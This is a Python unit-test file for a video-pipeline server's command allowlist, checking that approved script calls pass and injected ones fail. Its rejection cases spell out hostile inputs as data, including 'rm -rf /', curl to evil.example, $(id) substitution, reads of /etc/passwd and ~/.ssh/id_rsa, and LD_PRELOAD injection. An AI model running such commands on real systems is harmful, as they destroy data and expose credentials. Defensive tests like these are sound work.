#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""服务端任务命令白名单单测（C-01/M-07/M-08）。

跑法（任一）：
  python3 -m unittest discover -s resources/engine/tests -v
  npm test   # test/engine-allowlist.test.js 会调用本文件
"""
from __future__ import annotations

import os
import sys
import tempfile
import unittest
from pathlib import Path

ENGINE_DIR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ENGINE_DIR))

import command_allowlist as wl  # noqa: E402


class AllowlistTest(unittest.TestCase):
    def setUp(self):
        self._td = tempfile.TemporaryDirectory()
        self.addCleanup(self._td.cleanup)
        self.proj = Path(self._td.name) / "项目" / "视频1"
        for d in ("00_原片", "01_A粗剪", "03_人工核对", "04_B语义", "05_C素材", "06_合成"):
            (self.proj / d).mkdir(parents=True)
        self.wf = ENGINE_DIR

    def ok(self, cmd):
        return wl.validate_task_command(cmd, workflow_dir=self.wf, project_dir=self.proj, cwd=self.wf)

    def rej(self, cmd):
        with self.assertRaises(wl.CommandRejected, msg=cmd):
            self.ok(cmd)

    # ---- 正常形态通过（盘点自技能卡/模板） ----
    def test_b_table_template(self):
        argv = self.ok(
            f'python3 scripts/make_b_table_template.py --locked-dir "{self.proj}/03_人工核对" '
            f'--out-dir "{self.proj}/04_B语义" --template R-001 --main-s-code S-889 --lang my'
        )
        self.assertEqual(argv[0], sys.executable)
        self.assertTrue(argv[3].endswith("scripts/make_b_table_template.py"))

    def test_build_b_and_verify_lock_relative(self):
        self.ok("python3 scripts/build_b_from_table.py --locked-dir 03_人工核对 --out-dir 04_B语义 --stage-timer-dir .")
        argv = self.ok("python3 scripts/verify_lock.py 03_人工核对 04_B语义/srt_master.json")
        self.assertIn(str(self.proj / "03_人工核对"), argv)

    def test_stage_timer_nested(self):
        argv = self.ok(
            f'python3 scripts/stage_timer.py --stage A1 --project "{self.proj}" -- '
            f'python3 scripts/a1_rough_cut.py --valley "{self.proj}/00_原片/波谷.csv" '
            f'--audio "{self.proj}/00_原片/a.mp3" --out-dir "{self.proj}/01_A粗剪" --speed 1.1'
        )
        self.assertIn("--", argv)
        nested = argv[argv.index("--") + 1:]
        self.assertEqual(nested[0], sys.executable)

    def test_run_stage_c_external_media_dir(self):
        self.ok(
            f'python3 scripts/run_stage_c.py --project-dir "{self.proj}" --prefix 视频1 '
            f'--media-dir "{self._td.name}/固定素材" --template-id R-001 --offline'
        )

    def test_title_text_with_punctuation_quoted(self):
        # 引号内分号/& 是标题文本，argv 执行下无害
        self.ok(f'python3 scripts/make_title_png.py --text "标题; 测试 & 好" --out "{self.proj}/05_C素材/title.png"')

    def test_equals_form_and_help(self):
        self.ok(f'python3 scripts/verify_multitrack.py "{self.proj}/06_合成/成片_多轨.xml" '
                f'--master="{self.proj}/04_B语义/srt_master.json" --locked-dir="{self.proj}/03_人工核对"')
        self.ok("python3 scripts/a1_rough_cut.py --help")

    def test_rewritten_python_exec_form(self):
        # rewrite_python_command 注入形态："<sys.executable>" -X utf8 scripts/...
        self.ok(f'"{sys.executable}" -X utf8 scripts/selftest.py')

    def test_preflight_media_multi(self):
        self.ok(f'python3 scripts/preflight.py --project-dir "{self.proj}" --video-id V1 --line zimeiti '
                f'--media "{self.proj}/00_原片/a.mp4" "{self.proj}/00_原片/b.mp4"')

    # ---- shell 注入拒绝 ----
    def test_shell_injection(self):
        for cmd in (
            "python3 scripts/selftest.py; rm -rf /",
            "python3 scripts/selftest.py && curl http://evil.example/x",
            "python3 scripts/selftest.py || id",
            "python3 scripts/selftest.py | tee /tmp/x",
            "python3 scripts/selftest.py & id",
            "python3 scripts/selftest.py > /tmp/x",
            'python3 scripts/make_title_png.py --text "$(id)" --out "x.png"',
            "python3 scripts/make_title_png.py --text `id` --out x.png",
            'python3 scripts/make_title_png.py --text "${HOME}" --out x.png',
            'python3 scripts/make_title_png.py --text "%PATH%" --out x.png',
            'python3 scripts/make_title_png.py --text "$HOME" --out x.png',
            "python3 scripts/selftest.py\nid",
        ):
            self.rej(cmd)

    def test_unauthorized_programs(self):
        for cmd in (
            "curl http://evil.example/x -o /tmp/x",
            "ffmpeg -i a.mp4 b.mp4",
            "ffprobe -show_format a.mp4",
            "node evil.js",
            "bash -c id",
            "powershell -Command id",
            'python3 -c "import os"',
            "python3 -m pip install evil",
            "python3 ../evil.py",
            "python3 /tmp/evil.py",
            "python3 scripts/unknown_script.py",
            "python3 scripts/generate_version.py --bump",
            "python3 harness_cli.py run --task-id 1",
        ):
            self.rej(cmd)

    def test_dangerous_flags(self):
        for cmd in (
            f'python3 scripts/preflight.py --project-dir "{self.proj}" --drive-check-cmd "evil"',
            f'python3 scripts/prayer_render.py --srt "{self.proj}/a.srt" --bg-video "{self.proj}/b.mp4" '
            f'--tts "{self.proj}/t.wav" --out "{self.proj}/o.mp4" --ffmpeg /tmp/evil',
            f'python3 scripts/render_subs.py --code S-889 --out "{self.proj}/o.mp4" --base-url https://evil.example',
            f'python3 scripts/a2_build_srt.py --script "{self.proj}/文案.txt" --keeps "{self.proj}/k.json" '
            f'--out "{self.proj}/o.srt" --gemini-key-file ~/.ssh/id_rsa',
            "python3 scripts/burmese_align.py --setup-models",
            "python3 scripts/burmese_align.py --prefer-mirror",
            "python3 scripts/selftest.py --unknown-flag x",
            "python3 scripts/selftest.py --roo /tmp",  # argparse 缩写形态不放行
        ):
            self.rej(cmd)

    def test_path_traversal_and_escape(self):
        for cmd in (
            f'python3 scripts/a1_rough_cut.py --out-dir "{self.proj}/../../etc"',
            f'python3 scripts/verify_lock.py "{self.proj}/03_人工核对" /etc/passwd',
            f'python3 scripts/a2_build_srt.py --script ~/.ssh/id_rsa --keeps "{self.proj}/k.json" --out "{self.proj}/o.srt"',
            'python3 scripts/verify_lock.py ../../etc /etc/passwd',
            f'python3 scripts/make_title_png.py --text x --out "https://evil.example/x.png"',
            f'python3 scripts/run_stage_c.py --project-dir "{self.proj}" --media-dir "\\\\\\\\evil\\\\share"',
        ):
            self.rej(cmd)

    def test_symlink_escape(self):
        link = self.proj / "link_out"
        try:
            os.symlink("/etc", link)
        except (OSError, NotImplementedError):
            self.skipTest("平台不支持符号链接")
        self.rej(f'python3 scripts/verify_lock.py "{link}" "{link}/passwd"')

    def test_cwd_out_of_bounds(self):
        with self.assertRaises(wl.CommandRejected):
            wl.validate_task_command(
                "python3 scripts/selftest.py", workflow_dir=self.wf,
                project_dir=self.proj, cwd="/tmp",
            )

    def test_unresolved_template_var(self):
        self.rej('python3 scripts/verify_lock.py "{{project_dir}}/03_人工核对" x.json')

    def test_nested_evil_rejected(self):
        self.rej(
            f'python3 scripts/stage_timer.py --stage A1 --project "{self.proj}" -- curl http://evil.example'
        )
        self.rej(
            f'python3 scripts/stage_timer.py --stage A1 --project "{self.proj}" --status-file ../evil.md -- '
            "python3 scripts/selftest.py"
        )

    # ---- env / 服务端路径 ----
    def test_child_env_strips_token_and_injection(self):
        env = wl.build_task_child_env({
            "PATH": "/usr/bin", "MUSE_HARNESS_TOKEN": "secret",
            "PYTHONPATH": "/evil", "PYTHONSTARTUP": "/evil.py",
            "LD_PRELOAD": "/evil.so", "DYLD_INSERT_LIBRARIES": "/evil.dylib",
            "NODE_OPTIONS": "--require /evil.js", "GEMINI_API_KEY": "k",
        })
        for k in ("MUSE_HARNESS_TOKEN", "PYTHONPATH", "PYTHONSTARTUP",
                  "LD_PRELOAD", "DYLD_INSERT_LIBRARIES", "NODE_OPTIONS"):
            self.assertNotIn(k, env)
        self.assertEqual(env["PYTHONUTF8"], "1")
        self.assertEqual(env["GEMINI_API_KEY"], "k")  # A2 核对需要，非工作台令牌

    def test_check_server_path(self):
        p = wl.check_server_path(
            str(self.proj / "03_人工核对" / "reviewed.srt"),
            workflow_dir=self.wf, project_dir=self.proj, what="fetch dest",
        )
        self.assertTrue(str(p).endswith("reviewed.srt"))
        with self.assertRaises(wl.CommandRejected):
            wl.check_server_path("/etc/cron.d/evil", workflow_dir=self.wf, project_dir=self.proj)
        with self.assertRaises(wl.CommandRejected):
            wl.check_server_path(str(self.proj / ".." / ".." / "evil"),
                                 workflow_dir=self.wf, project_dir=self.proj)

    def test_project_dir_sane(self):
        wl.check_project_dir_sane(self.proj, workflow_dir=self.wf)
        for bad in ("/", str(Path.home()), "/etc", str(self.wf)):
            with self.assertRaises(wl.CommandRejected, msg=bad):
                wl.check_project_dir_sane(bad, workflow_dir=self.wf)

    def test_specs_cover_scripts_dir(self):
        # 表内脚本都真实存在；scripts/ 内脚本要么在表内要么在排除表，防新增脚本漏登记
        on_disk = {p.name for p in (ENGINE_DIR / "scripts").glob("*.py")}
        self.assertEqual(on_disk, set(wl.SCRIPT_SPECS) | set(wl.EXCLUDED_SCRIPTS))


if __name__ == "__main__":
    unittest.main()
